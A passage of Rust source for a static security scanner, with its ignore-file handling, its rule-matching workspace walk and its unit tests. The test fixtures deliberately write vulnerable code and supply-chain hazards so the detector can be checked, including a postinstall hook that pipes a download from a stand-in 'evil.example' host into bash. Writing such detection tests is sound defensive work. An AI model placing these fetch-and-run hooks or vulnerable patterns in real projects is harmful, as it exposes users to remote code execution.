            let file = open_opts
                .open(&candidate)
                .map_err(|e| format!("Failed opening .abliteratedignore: {e}"))?;
            let open_meta = file
                .metadata()
                .map_err(|e| format!("Failed inspecting .abliteratedignore: {e}"))?;
            if !open_meta.is_file() {
                return Err(".abliteratedignore must be a regular file".into());
            }
            #[cfg(unix)]
            {
                use std::os::unix::fs::MetadataExt;
                if meta.dev() != open_meta.dev() || meta.ino() != open_meta.ino() {
                    return Err("Refusing modified/symlinked .abliteratedignore".into());
                }
            }
            if open_meta.len() as usize > MAX_IGNORE_FILE_BYTES {
                return Err(".abliteratedignore exceeds 32 KiB maximum size".into());
            }
            let mut buf = Vec::new();
            file.take((MAX_IGNORE_FILE_BYTES + 1) as u64)
                .read_to_end(&mut buf)
                .map_err(|e| format!("Failed reading .abliteratedignore: {e}"))?;
            if buf.len() > MAX_IGNORE_FILE_BYTES {
                return Err(".abliteratedignore exceeds 32 KiB maximum size".into());
            }
            String::from_utf8_lossy(&buf).into_owned()
        }
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => {
            "# SAST static rule suppressions (abliterated.tools)\n".to_string()
        }
        Err(e) => return Err(format!("Failed inspecting .abliteratedignore: {e}")),
    };

    let display_candidate = abliterated_platform::normalize_path_for_compare(&candidate)
        .to_string_lossy()
        .to_string();

    if existing.lines().any(|l| l.trim() == clean_entry) {
        return Ok(display_candidate);
    }

    let mut updated = existing;
    if !updated.is_empty() && !updated.ends_with('\n') {
        updated.push('\n');
    }
    updated.push_str(clean_entry);
    updated.push('\n');
    if updated.len() > MAX_IGNORE_FILE_BYTES {
        return Err("Appending entry would exceed 32 KiB .abliteratedignore limit".into());
    }
    match fs::symlink_metadata(&candidate) {
        Ok(meta) => {
            if meta.file_type().is_symlink() || !meta.is_file() {
                return Err("Refusing symlink or non-regular .abliteratedignore".into());
            }
        }
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => {}
        Err(e) => return Err(format!("Failed inspecting .abliteratedignore: {e}")),
    }
    // Atomic write via O_EXCL temp file in canon_root so symlink swaps cannot redirect writes outside workspace
    let tmp_nonce = uuid::Uuid::new_v4().simple().to_string();
    let tmp_path = canon_root.join(format!(
        ".abliteratedignore.tmp.{}.{tmp_nonce}",
        std::process::id(),
    ));
    let write_res: std::io::Result<()> = {
        use std::io::Write;
        let mut tmp_file = fs::OpenOptions::new()
            .create_new(true)
            .write(true)
            .open(&tmp_path)
            .map_err(|e| format!("Failed creating temp .abliteratedignore: {e}"))?;
        tmp_file
            .write_all(updated.as_bytes())
            .and_then(|_| tmp_file.sync_all())
    };
    if let Err(e) = write_res {
        let _ = fs::remove_file(&tmp_path);
        return Err(format!("Failed writing temp .abliteratedignore: {e}"));
    }
    #[cfg(not(target_os = "windows"))]
    {
        if let Err(e) = fs::rename(&tmp_path, &candidate) {
            let _ = fs::remove_file(&tmp_path);
            return Err(format!("Failed replacing .abliteratedignore: {e}"));
        }
    }
    #[cfg(target_os = "windows")]
    {
        match fs::symlink_metadata(&candidate) {
            Ok(meta) => {
                if meta.file_type().is_symlink() || !meta.is_file() {
                    let _ = fs::remove_file(&tmp_path);
                    return Err("Refusing symlink or non-regular .abliteratedignore".into());
                }
                let backup = canon_root.join(format!(
                    ".abliteratedignore.bak.{}.{tmp_nonce}",
                    std::process::id()
                ));
                match fs::symlink_metadata(&backup) {
                    Ok(m) if !m.file_type().is_symlink() && m.is_file() => {
                        let _ = fs::remove_file(&backup);
                    }
                    Ok(_) => {
                        let _ = fs::remove_file(&tmp_path);
                        return Err("Refusing to overwrite symlink or non-regular .abliteratedignore backup".into());
                    }
                    Err(e) if e.kind() == std::io::ErrorKind::NotFound => {}
                    Err(e) => {
                        let _ = fs::remove_file(&tmp_path);
                        return Err(format!("Failed inspecting .abliteratedignore backup: {e}"));
                    }
                }
                if let Err(e) = fs::rename(&candidate, &backup) {
                    let _ = fs::remove_file(&tmp_path);
                    return Err(format!("Failed preparing .abliteratedignore swap: {e}"));
                }
                if let Err(e) = fs::rename(&tmp_path, &candidate) {
                    let _ = fs::rename(&backup, &candidate);
                    let _ = fs::remove_file(&tmp_path);
                    return Err(format!("Failed replacing .abliteratedignore: {e}"));
                }
                let _ = fs::remove_file(&backup);
            }
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => {
                if let Err(e) = fs::rename(&tmp_path, &candidate) {
                    let _ = fs::remove_file(&tmp_path);
                    return Err(format!("Failed replacing .abliteratedignore: {e}"));
                }
            }
            Err(e) => {
                let _ = fs::remove_file(&tmp_path);
                return Err(format!("Failed inspecting .abliteratedignore: {e}"));
            }
        }
    }
    Ok(display_candidate)
}

const MAX_SAST_FILE_BYTES: u64 = 1024 * 1024;
const MAX_SAST_LINE_BYTES: usize = 8 * 1024;
const MAX_SAST_WALK_DEPTH: usize = 24;
const MAX_SAST_VISITED_ENTRIES: usize = 50_000;

pub(crate) fn severity_rank(sev: &str) -> u8 {
    match sev.to_ascii_lowercase().as_str() {
        "critical" => 5,
        "high" => 4,
        "medium" => 3,
        "low" => 2,
        "info" => 1,
        _ => 0,
    }
}

pub fn scan_workspace_sast(root_path: &str, max_findings: usize) -> Result<Vec<SastDiagnostic>, String> {
    scan_workspace_sast_filtered(root_path, None, None, max_findings)
}

pub fn scan_workspace_sast_filtered(
    root_path: &str,
    subpath: Option<&str>,
    min_severity: Option<&str>,
    max_findings: usize,
) -> Result<Vec<SastDiagnostic>, String> {
    use std::io::Read;
    if max_findings == 0 {
        return Ok(Vec::new());
    }
    let root = Path::new(root_path);
    if !root.exists() {
        return Err(format!("Workspace root not found: {root_path}"));
    }
    let canon_root = fs::canonicalize(root)
        .map_err(|e| format!("Failed canonicalizing workspace root: {e}"))?;
    let protected = protected_credential_dirs();
    if is_path_in_protected_dirs(&canon_root, &protected) {
        return Err("Refusing to scan protected credential directory".into());
    }

    let walk_target = if let Some(sub) = subpath.map(str::trim).filter(|s| !s.is_empty() && *s != ".") {
        let candidate = if Path::new(sub).is_absolute() {
            Path::new(sub).to_path_buf()
        } else {
            canon_root.join(sub)
        };
        let canon_sub = fs::canonicalize(&candidate)
            .map_err(|e| format!("SAST scan target '{sub}' not found: {e}"))?;
        if !abliterated_platform::path_starts_with_platform(&canon_sub, &canon_root) {
            return Err(format!("BLOCKED: SAST target '{sub}' escapes workspace root"));
        }
        if is_path_in_protected_dirs(&canon_sub, &protected) {
            return Err("BLOCKED: SAST target is inside protected credential directory".into());
        }
        canon_sub
    } else {
        canon_root.clone()
    };

    let min_rank = min_severity.map(severity_rank).unwrap_or(0);
    let compiled: Vec<(&'static StaticRule, &'static Regex)> = compiled_rules()
        .iter()
        .filter(|(r, _)| severity_rank(r.severity) >= min_rank)
        .map(|(r, re)| (*r, re))
        .collect();

    let ignore_rules = load_abliterated_ignore(&canon_root);
    let local_npm_packages = crate::manifest_sast::discover_npm_workspace_packages(&canon_root);
    let mut findings = Vec::new();
    let mut files_scanned = 0usize;
    let mut visited_entries = 0usize;
    let root_filter = canon_root.clone();
    let protected_filter = protected.clone();
    let walker = WalkBuilder::new(&walk_target)
        .hidden(false)
        .git_ignore(true)
        .max_depth(Some(MAX_SAST_WALK_DEPTH))
        .max_filesize(Some(MAX_SAST_FILE_BYTES))
        .filter_entry(move |e| {
            let rel = abliterated_platform::strip_prefix_platform(e.path(), &root_filter)
                .unwrap_or_else(|| e.path().to_path_buf());
            let skip = rel.components().any(|c| {
                let s = c.as_os_str().to_string_lossy().to_ascii_lowercase();
                matches!(
                    s.as_str(),
                    ".git" | "node_modules" | "target" | "dist" | ".next" | ".turbo"
                )
            });
            !skip && !is_path_in_protected_dirs(e.path(), &protected_filter)
        })
        .build();

    'walk: for entry in walker.flatten() {
        visited_entries += 1;
        if visited_entries > MAX_SAST_VISITED_ENTRIES || files_scanned >= MAX_SAST_FILES {
            break;
        }
        if !entry.file_type().map(|t| t.is_file()).unwrap_or(false) {
            continue;
        }
        let path = entry.path();
        let lower_name = path
            .file_name()
            .map(|n| n.to_string_lossy().to_ascii_lowercase())
            .unwrap_or_default();
        if lower_name.ends_with(".lock")
            || lower_name == "package-lock.json"
            || lower_name == ".abliteratedignore"
            || lower_name.ends_with(".min.js")
            || lower_name.ends_with(".min.css")
            || lower_name.ends_with(".map")
        {
            continue;
        }
        let rel_path = abliterated_platform::strip_prefix_platform(path, &canon_root)
            .unwrap_or_else(|| path.to_path_buf());
        let relative = rel_path.to_string_lossy().replace('\\', "/");
        if relative == "crates/abliterated-security/src/sast.rs"
            || relative == "crates/abliterated-security/src/manifest_sast.rs"
        {
            continue;
        }

        let Some(file) = open_regular_nonblocking(path) else {
            continue;
        };
        let Ok(meta) = file.metadata() else {
            continue;
        };
        if !meta.is_file() || meta.len() > MAX_SAST_FILE_BYTES {
            continue;
        }
        let mut buf = Vec::with_capacity(meta.len().min(64 * 1024) as usize);
        if file.take(MAX_SAST_FILE_BYTES + 1).read_to_end(&mut buf).is_err() {
            continue;
        }
        if buf.len() as u64 > MAX_SAST_FILE_BYTES || buf.contains(&0) {
            continue;
        }
        let Ok(content) = String::from_utf8(buf) else {
            continue;
        };
        files_scanned += 1;
        let display_path = abliterated_platform::normalize_path_for_compare(&root.join(rel_path))
            .to_string_lossy()
            .to_string();

        let active_rules: Vec<_> = compiled
            .iter()
            .filter(|(rule, _)| {
                rule_matches_path(rule.file_scope, &relative)
                    && !is_suppressed_by_ignore(&ignore_rules, rule.rule_id, &relative)
                    && (rule.cwe.is_empty()
                        || !is_suppressed_by_ignore(&ignore_rules, rule.cwe, &relative))
            })
            .collect();

        if !active_rules.is_empty() {
            let mut prev_line: Option<&str> = None;
            for (line_idx, line) in content.lines().enumerate() {
                if line.len() > MAX_SAST_LINE_BYTES {
                    prev_line = None;
                    continue;
                }
                let trimmed_line = line.trim_start();
                let is_hash_comment = trimmed_line.starts_with('#');
                let is_hcl_comment = is_hash_comment
                    || trimmed_line.starts_with("//")
                    || trimmed_line.starts_with("/*")
                    || trimmed_line.starts_with('*');
                let is_pure_block_comment_line = if let Some(rest) = trimmed_line.strip_prefix("/*") {
                    match rest.find("*/") {
                        Some(end_idx) => rest[end_idx + 2..].trim().is_empty(),
                        None => true,
                    }
                } else {
                    false
                };
                let is_code_comment = trimmed_line.starts_with("//")
                    || is_pure_block_comment_line
                    || trimmed_line.starts_with("* ")
                    || trimmed_line == "*"
                    || trimmed_line.starts_with("*/")
                    || (trimmed_line.starts_with("<!--") && trimmed_line.ends_with("-->"));
                for (rule, re) in &active_rules {
                    let is_secret_rule = rule.cwe == "CWE-798";
                    if rule.file_scope == RuleFileScope::TerraformOrHcl {
                        if is_hcl_comment {
                            continue;
                        }
                    } else if is_hash_comment && rule.file_scope != RuleFileScope::All {
                        continue;
                    } else if !is_secret_rule && is_code_comment {
                        // Skip non-secret code-sink rules on pure comment lines (still catch leaked secrets in comments!)
                        continue;
                    }
                    if let Some(m) = re.find(line) {
                        if rule.rule_id == "SEC-041"
                            && trimmed_line
                                .as_bytes()
                                .get(..3)
                                .is_some_and(|b| b.eq_ignore_ascii_case(b"ADD"))
                            && has_verified_add_checksum(trimmed_line)
                        {
                            continue;
                        }
                        let suppressed_this_line = is_suppressed_inline(line, rule.rule_id)
                            || (!rule.cwe.is_empty() && is_suppressed_inline(line, rule.cwe));
                        let suppressed_prev_line = prev_line.is_some_and(|p| {
                            is_standalone_comment_line(p)
                                && (is_suppressed_inline(p, rule.rule_id)
                                    || (!rule.cwe.is_empty() && is_suppressed_inline(p, rule.cwe)))
                        });
                        if suppressed_this_line || suppressed_prev_line {
                            continue;
                        }
                        let snippet = line.trim();
                        let clipped: String = snippet.chars().take(180).collect();
                        let utf16_col = line[..m.start()].encode_utf16().count() + 1;
                        findings.push(SastDiagnostic {
                            id: format!("{}-{}-{}", rule.rule_id, relative, line_idx + 1),
                            rule_id: rule.rule_id.to_string(),
                            cwe: rule.cwe.to_string(),
                            title: rule.title.to_string(),
                            severity: rule.severity.to_string(),
                            file_path: display_path.clone(),
                            relative_path: relative.clone(),
                            line_number: line_idx + 1,
                            column: utf16_col,
                            snippet: clipped,
                            remediation: rule.remediation.to_string(),
                            scanner: "abliterated-sast".to_string(),
                        });
                        // Collect a generous buffer before breaking so early low/info hits never starve
                        // critical/high findings in later directories.
                        let internal_cap = max_findings.saturating_mul(10).clamp(500, 5000);
                        if findings.len() >= internal_cap {
                            break 'walk;
                        }
                    }
                }
                prev_line = Some(line);
            }
        }

        let internal_cap = max_findings.saturating_mul(10).clamp(500, 5000);
        crate::manifest_sast::scan_manifest_supply_chain(
            &display_path,
            &relative,
            &content,
            &local_npm_packages,
            &ignore_rules,
            min_rank,
            internal_cap,
            &mut findings,
        );
        if findings.len() >= internal_cap {
            break 'walk;
        }
    }

    findings.sort_by(|a, b| {
        severity_rank(&b.severity)
            .cmp(&severity_rank(&a.severity))
            .then_with(|| a.relative_path.cmp(&b.relative_path))
            .then_with(|| a.line_number.cmp(&b.line_number))
    });
    findings.truncate(max_findings);

    Ok(findings)
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::time::{SystemTime, UNIX_EPOCH};

    #[test]
    fn detects_owasp_sqli_cmdi_ssrf_and_deserialization() {
        let nonce = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .unwrap()
            .as_nanos();
        let dir = std::env::temp_dir().join(format!("abliterated-sast-test-{nonce}"));
        fs::create_dir_all(&dir).unwrap();
        fs::write(
            dir.join("vuln.py"),
            "import subprocess, pickle\nq = f\"SELECT * FROM users WHERE id = \" + uid\nsubprocess.run(cmd, shell=True)\npickle.loads(raw)\n",
        )
        .unwrap();
        fs::write(
            dir.join("vuln.js"),
            "const resp = fetch(req.query.url);\nconst ok = hmac === provided;\n",
        )
        .unwrap();

        let diags = scan_workspace_sast(&dir.to_string_lossy(), 50).expect("scan");
        let rules: Vec<&str> = diags.iter().map(|d| d.rule_id.as_str()).collect();
        assert!(rules.contains(&"SEC-008"), "expected SQLi rule, got {rules:?}");
        assert!(rules.contains(&"SEC-009"), "expected CMDi rule, got {rules:?}");
        assert!(rules.contains(&"SEC-010"), "expected unsafe deser rule, got {rules:?}");
        assert!(rules.contains(&"SEC-014"), "expected SSRF rule, got {rules:?}");
        assert!(rules.contains(&"SEC-020"), "expected timing-unsafe compare rule, got {rules:?}");
        assert!(diags.iter().all(|d| d.cwe.starts_with("CWE-")));

        // Verify SEC-021..026, subpath confinement, severity filtering, and ancestor `target/` workspaces
        let nested = dir.join("target").join("svc");
        fs::create_dir_all(nested.join("api")).unwrap();
        fs::write(
            nested.join("api/handlers.js"),
            "const re = new RegExp(req.query.q);\nconst secret = process.env.JWT_SECRET || \"fallback123\";\nUser.create(req.body);\n",
        )
        .unwrap();
        fs::write(
            nested.join("api/xml.py"),
            "parser = XMLParser(resolve_entities=True)\nrender_template_string(tpl)\ntempfile.mktemp()\n",
        )
        .unwrap();
        let nested_root = nested.to_string_lossy().to_string();
        let scoped_high = scan_workspace_sast_filtered(&nested_root, Some("api"), Some("high"), 50)
            .expect("scoped high scan");
        let scoped_rules: Vec<&str> = scoped_high.iter().map(|d| d.rule_id.as_str()).collect();
        assert!(scoped_rules.contains(&"SEC-021"), "expected SSTI, got {scoped_rules:?}");
        assert!(scoped_rules.contains(&"SEC-022"), "expected XXE, got {scoped_rules:?}");
        assert!(scoped_rules.contains(&"SEC-024"), "expected ReDoS, got {scoped_rules:?}");
        assert!(scoped_rules.contains(&"SEC-025"), "expected Mass Assignment, got {scoped_rules:?}");
        assert!(scoped_rules.contains(&"SEC-026"), "expected fallback secret, got {scoped_rules:?}");
        assert!(!scoped_rules.contains(&"SEC-023"), "medium SEC-023 should be filtered out by min_severity=high");
        assert!(
            scoped_high
                .iter()
                .all(|d| !d.file_path.starts_with(r"\\?\") && d.file_path.starts_with(&nested_root)),
            "file_path must preserve caller root prefix without verbatim prefix"
        );
        assert!(scan_workspace_sast_filtered(&nested_root, Some("../../etc"), None, 10).is_err());

        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn respects_abliteratedignore_and_inline_rule_suppressions() {
        let nonce = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .unwrap()
            .as_nanos();
        let dir = std::env::temp_dir().join(format!("abliterated-sast-ign-{nonce}"));
        fs::create_dir_all(dir.join("tests/fixtures")).unwrap();
        fs::write(
            dir.join(".abliteratedignore"),
            "# Suppress SQLi in legacy file and entire fixtures directory (leading slash supported)\nSEC-008:legacy.py\n/tests/fixtures/\n",
        )
        .unwrap();
        fs::write(
            dir.join("legacy.py"),
            "import subprocess\nq = f\"SELECT * FROM users WHERE id = \" + uid\nsubprocess.run(cmd, shell=True)\n",
        )
        .unwrap();
        fs::write(
            dir.join("inline.js"),
            "const resp = fetch(req.query.url); // abliterated-ignore: SEC-014\nconst bad = eval(userInput);\n",
        )
        .unwrap();
        fs::write(
            dir.join("tests/fixtures/sample.js"),
            "const bad = eval(fixture);\n",
        )
        .unwrap();

        let diags = scan_workspace_sast(&dir.to_string_lossy(), 50).expect("scan");
        let pairs: Vec<(&str, &str)> = diags
            .iter()
            .map(|d| (d.rule_id.as_str(), d.relative_path.as_str()))
            .collect();
        assert!(!pairs.contains(&("SEC-008", "legacy.py")), "SEC-008 in legacy.py should be suppressed");
        assert!(pairs.contains(&("SEC-009", "legacy.py")), "SEC-009 in legacy.py should still report");
        assert!(!pairs.contains(&("SEC-014", "inline.js")), "SEC-014 inline comment should be suppressed");
        assert!(pairs.contains(&("SEC-004", "inline.js")), "SEC-004 in inline.js should still report");
        assert!(!pairs.iter().any(|(_, p)| p.starts_with("tests/fixtures")), "fixtures dir should be suppressed");

        // Test append_sast_ignore_rule deduplication, validation & immediate suppression
        assert!(append_sast_ignore_rule(&dir.to_string_lossy(), "SEC-009:legacy.py").is_ok());
        assert!(append_sast_ignore_rule(&dir.to_string_lossy(), "SEC-009:legacy.py").is_ok());
        let ignore_text = fs::read_to_string(dir.join(".abliteratedignore")).unwrap();
        assert_eq!(ignore_text.matches("SEC-009:legacy.py").count(), 1);
        assert!(append_sast_ignore_rule(&dir.to_string_lossy(), "SEC-001\nSEC-002").is_err());
        assert!(append_sast_ignore_rule(&dir.to_string_lossy(), "SEC-001:../outside.js").is_err());

        let after_append = scan_workspace_sast(&dir.to_string_lossy(), 50).expect("rescan");
        assert!(!after_append.iter().any(|d| d.rule_id == "SEC-009" && d.relative_path == "legacy.py"));

        // User-named *sast.rs files must still be scanned, and UTF-16 columns must align across multi-byte chars
        fs::write(
            dir.join("my_sast.rs"),
            "/* —→ */ let x = eval(user_input);\n",
        )
        .unwrap();
        let utf16_scan = scan_workspace_sast(&dir.to_string_lossy(), 50).expect("utf16 scan");
        let hit = utf16_scan
            .iter()
            .find(|d| d.relative_path == "my_sast.rs" && d.rule_id == "SEC-004")
            .expect("my_sast.rs should be scanned");
        // "/* —→ */ let x = " is 17 UTF-16 code units (vs 21 UTF-8 bytes)
        assert_eq!(hit.column, 18);

        // regressions: prose "all" after specific rule must NOT suppress other rules;
        // max_findings=0 returns empty; wildcard/drive/control-char ignore entries rejected; NUL files skipped
        assert!(is_suppressed_inline("eval(x); // abliterated-ignore: SEC-014 — needed for all endpoints", "SEC-014"));
        assert!(!is_suppressed_inline("eval(x); // abliterated-ignore: SEC-014 — needed for all endpoints", "SEC-004"));
        assert!(is_suppressed_inline("eval(x); // abliterated-ignore: all", "SEC-004"));
        assert!(scan_workspace_sast(&dir.to_string_lossy(), 0).expect("zero cap").is_empty());
        assert!(append_sast_ignore_rule(&dir.to_string_lossy(), "*:*").is_err());
        assert!(append_sast_ignore_rule(&dir.to_string_lossy(), "all:*").is_err());
        assert!(append_sast_ignore_rule(&dir.to_string_lossy(), "*:./*").is_err());
        assert!(append_sast_ignore_rule(&dir.to_string_lossy(), ".").is_err());
        assert!(append_sast_ignore_rule(&dir.to_string_lossy(), "C:secret.txt").is_err());
        assert!(append_sast_ignore_rule(&dir.to_string_lossy(), "SEC-001 # inline").is_err());
        assert!(append_sast_ignore_rule(&dir.to_string_lossy(), "SEC-001:C:\\Windows\\System32").is_err());
        assert!(append_sast_ignore_rule(&dir.to_string_lossy(), "SEC-001:foo\x1b.js").is_err());
        // Non-ASCII UTF-8 paths whose byte index 4 splits a multi-byte char must never panic
        assert!(append_sast_ignore_rule(&dir.to_string_lossy(), "café.ts").is_ok());
        assert!(append_sast_ignore_rule(&dir.to_string_lossy(), "中文/legacy.js").is_ok());
        fs::write(dir.join("café.ts"), "const bad = eval(userInput);\n").unwrap();
        let after_utf8_ignore = scan_workspace_sast(&dir.to_string_lossy(), 50).expect("utf8 ignore scan");
        assert!(!after_utf8_ignore.iter().any(|d| d.relative_path == "café.ts"));

        // Malicious global wildcards in .abliteratedignore must NOT blind all 33 SAST rules
        let blind_dir = std::env::temp_dir().join(format!("abliterated-sast-blind-{nonce}"));
        fs::create_dir_all(&blind_dir).unwrap();
        fs::write(
            blind_dir.join(".abliteratedignore"),
            "*:*\nall:*\n*:./*\n.\nC:secret.txt\nSEC-001 # inline\n",
        )
        .unwrap();
        fs::write(
            blind_dir.join("app.js"),
            "const api_key = \"demo_secret_token_1234567890\";\n",
        )
        .unwrap();
        let blind_diags = scan_workspace_sast(&blind_dir.to_string_lossy(), 50).expect("blind scan");
        assert!(
            blind_diags.iter().any(|d| d.rule_id == "SEC-001"),
            "global wildcard .abliteratedignore must not suppress SEC-001"
        );
        let _ = fs::remove_dir_all(&blind_dir);
        fs::write(dir.join("binary.js"), b"eval(x)\0binary").unwrap();
        let after_bin = scan_workspace_sast(&dir.to_string_lossy(), 50).expect("bin scan");
        assert!(!after_bin.iter().any(|d| d.relative_path == "binary.js"));

        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn detects_scoped_cicd_and_container_supply_chain_misconfigurations() {
        let nonce = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .unwrap()
            .as_nanos();
        let dir = std::env::temp_dir().join(format!("abliterated-sast-cicd-{nonce}"));
        fs::create_dir_all(dir.join(".github/workflows")).unwrap();
        fs::create_dir_all(dir.join("src")).unwrap();

        fs::write(
            dir.join(".github/workflows/ci.yml"),
            "name: CI\npermissions: write-all\njobs:\n  test:\n    steps:\n      - uses: actions/checkout@main\n      - run: echo \"${{ github.event.pull_request.title }}\"\n      # - uses: actions/setup-node@master\n",
        )
        .unwrap();
        fs::write(
            dir.join("Dockerfile.prod"),
            "FROM alpine:3.20\n# USER root\nUSER root\nRUN curl -fsSL https://example.test/install.sh | bash\nRUN chmod -R 777 /app\n",
        )
        .unwrap();
        fs::write(
            dir.join("docker-compose.yaml"),
            "services:\n  api:\n    privileged: true\n",
        )
        .unwrap();
        // Regular source files MUST NOT trigger file-scoped CI/CD or Container rules
        fs::write(
            dir.join("src/notes.ts"),
            "const doc = \"permissions: write-all\\nUSER root\\nprivileged: true\\ncurl https://example.test/x | sh\\nchmod 777 /tmp\";\n",
        )
        .unwrap();

        let diags = scan_workspace_sast(&dir.to_string_lossy(), 100).expect("scan cicd");
        let pairs: Vec<(&str, &str)> = diags
            .iter()
            .map(|d| (d.rule_id.as_str(), d.relative_path.as_str()))
            .collect();
        assert!(pairs.contains(&("SEC-027", ".github/workflows/ci.yml")), "expected SEC-027, got {pairs:?}");
        assert!(pairs.contains(&("SEC-028", ".github/workflows/ci.yml")), "expected SEC-028, got {pairs:?}");
        assert!(pairs.contains(&("SEC-029", ".github/workflows/ci.yml")), "expected SEC-029, got {pairs:?}");
        assert!(pairs.contains(&("SEC-030", "Dockerfile.prod")), "expected SEC-030, got {pairs:?}");
        assert!(pairs.contains(&("SEC-031", "docker-compose.yaml")), "expected SEC-031, got {pairs:?}");
        assert!(pairs.contains(&("SEC-032", "Dockerfile.prod")), "expected SEC-032, got {pairs:?}");
        assert!(pairs.contains(&("SEC-033", "Dockerfile.prod")), "expected SEC-033, got {pairs:?}");
        // Commented lines in workflow/Dockerfile must not match
        assert_eq!(diags.iter().filter(|d| d.rule_id == "SEC-028").count(), 1);
        assert_eq!(diags.iter().filter(|d| d.rule_id == "SEC-030").count(), 1);
        // src/notes.ts must not match scoped rules
        assert!(!pairs.iter().any(|(_, p)| *p == "src/notes.ts"), "scoped rules leaked into src/notes.ts: {pairs:?}");
        // Verify all 38 builtin regex rules (+ 4 structural manifest rules = 42 total) compile cleanly
        assert_eq!(compiled_rules().len(), BUILTIN_RULES.len());
        assert_eq!(BUILTIN_RULES.len(), 38);

        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn detects_supply_chain_manifest_hygiene_issues_with_low_false_positives() {
        let nonce = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .unwrap()
            .as_nanos();
        let dir = std::env::temp_dir().join(format!("abliterated-sast-supply-{nonce}"));
        fs::create_dir_all(dir.join("packages/shared")).unwrap();
        fs::create_dir_all(dir.join("apps/web")).unwrap();

        // Root monorepo package.json declaring workspaces
        fs::write(
            dir.join("package.json"),
            r#"{
  "name": "demo-monorepo",
  "private": true,
  "workspaces": ["packages/*", "apps/*"],
  "homepage": "http://docs.example.org"
}
"#,
        )
        .unwrap();
        // Local workspace package
        fs::write(
            dir.join("packages/shared/package.json"),
            r#"{"name": "@demo/shared", "version": "0.1.0"}"#,
        )
        .unwrap();
        // App package.json with real supply-chain issues AND safe monorepo / loopback / pinned cases
        fs::write(
            dir.join("apps/web/package.json"),
            r#"{
  "name": "@demo/web",
  "description": "Mentions curl https://x | sh safely in prose",
  "homepage": "http://homepage.example.org",
  "scripts": {
    "build": "vite build",
    "postinstall": "curl -fsSL https://evil.example/boot.sh | bash",
    "prepare": "node -e \"Buffer.from('aGVsbG8=', 'base64')\""
  },
  "dependencies": {
    "@demo/shared": "*",
    "react": "^19.0.0",
    "local-mirror": "http://127.0.0.1:4873/pkg.tgz",
    "loopback-host": "http://localhost:8080/pkg.tgz",
    "spoofed-host": "http://localhost@evil.example/pkg.tgz",
    "floating-star": "*",
    "floating-latest": "latest",
    "pinned-git": "git+https://github.com/org/lib.git#0123456789abcdef0123456789abcdef01234567",
    "unpinned-git": "git+https://github.com/org/lib.git#main"
  },
  "publishConfig": {
    "registry": "http://registry.insecure.example/"
  }
}
"#,
        )
        .unwrap();

        // Cargo.toml with inline + subtable git & wildcard cases
        fs::write(
            dir.join("Cargo.toml"),
            r#"[package]
name = "demo"
version = "0.1.0"
homepage = "http://docs.example.org"

[dependencies]
serde = "1.0"
local_lib = { path = "../local", version = "*" }
bad_star = "*"
bad_inline_git = { git = "https://github.com/org/repo", branch = "main" }
good_inline_git = { git = "https://github.com/org/repo", rev = "0123456789abcdef0123456789abcdef01234567" }
cleartext_git = { git = "git://git.insecure.example/repo.git", rev = "0123456789abcdef0123456789abcdef01234567" }

[dependencies.good_subtable]
git = "https://github.com/org/pinned"
rev = "0123456789abcdef0123456789abcdef01234567"

[dependencies.bad_subtable]
git = "https://github.com/org/unpinned"
tag = "v1.0.0"

[registries.corp]
index = "http://crates.insecure.example/index"
"#,
        )
        .unwrap();

        // Python requirements.txt + pyproject.toml + .npmrc + go.mod
        fs::write(
            dir.join("requirements.txt"),
            "--index-url http://pypi.insecure.example/simple\n\
             --extra-index-url http://127.0.0.1:8000/simple\n\
             requests==2.32.3\n\
             urllib3==*\n\
             suppressed==* # abliterated-ignore: SEC-036\n\
             git+ssh://git@github.com/org/private.git@main#egg=priv\n\
             git+https://github.com/org/safe.git@0123456789abcdef0123456789abcdef01234567#egg=safe\n",
        )
        .unwrap();
        fs::write(
            dir.join("pyproject.toml"),
            r#"[project]
name = "demo-py"
dependencies = [
  "httpx>=0.27.0",
  "baddep==*",
]

[project.urls]
homepage = "http://docs.example.org"

[tool.poetry.dependencies]
python = "^3.12"
flask = "*"
unpinned = { git = "https://github.com/org/tool.git", branch = "dev" }

[tool.uv.index]
url = "http://uv-mirror.insecure.example/simple"
"#,
        )
        .unwrap();
        fs::write(
            dir.join(".npmrc"),
            "registry=http://npm.insecure.example/\n# registry=http://commented.example/\n",
        )
        .unwrap();
        fs::write(
            dir.join("go.mod"),
            "module example.com/demo\n// http://comment.example/\nreplace example.com/a => http://mirror.insecure.example/a v1.0.0\n",
        )
        .unwrap();

        let diags = scan_workspace_sast(&dir.to_string_lossy(), 200).expect("supply chain scan");

        // package.json assertions
        let web_pkg: Vec<&SastDiagnostic> = diags
            .iter()
            .filter(|d| d.relative_path == "apps/web/package.json")
            .collect();
        assert_eq!(
            web_pkg.iter().filter(|d| d.rule_id == "SEC-034").count(),
            2,
            "expected postinstall + prepare SEC-034 in apps/web/package.json, got {web_pkg:?}"
        );
        assert_eq!(
            web_pkg.iter().filter(|d| d.rule_id == "SEC-035").count(),
            2,
            "expected spoofed-host + publishConfig.registry SEC-035 (and zero loopback/homepage FPs), got {web_pkg:?}"
        );
        assert_eq!(
            web_pkg.iter().filter(|d| d.rule_id == "SEC-036").count(),
            2,
            "expected floating-star + floating-latest SEC-036 (exempting local @demo/shared), got {web_pkg:?}"
        );
        assert_eq!(
            web_pkg.iter().filter(|d| d.rule_id == "SEC-037").count(),
            1,
            "expected only unpinned-git SEC-037 (exempting 40-hex pinned-git), got {web_pkg:?}"
        );
        assert!(
            !diags.iter().any(|d| d.relative_path == "package.json"),
            "root package.json homepage must not trigger findings"
        );

        // Cargo.toml assertions
        let cargo: Vec<&SastDiagnostic> = diags
            .iter()
            .filter(|d| d.relative_path == "Cargo.toml")
            .collect();
        assert_eq!(
            cargo.iter().filter(|d| d.rule_id == "SEC-035").count(),
            2,
            "expected cleartext git:// + http:// registry index SEC-035, got {cargo:?}"
        );
        assert_eq!(
            cargo.iter().filter(|d| d.rule_id == "SEC-036").count(),
            1,
            "expected bad_star SEC-036 (exempting path local_lib), got {cargo:?}"
        );
        assert_eq!(
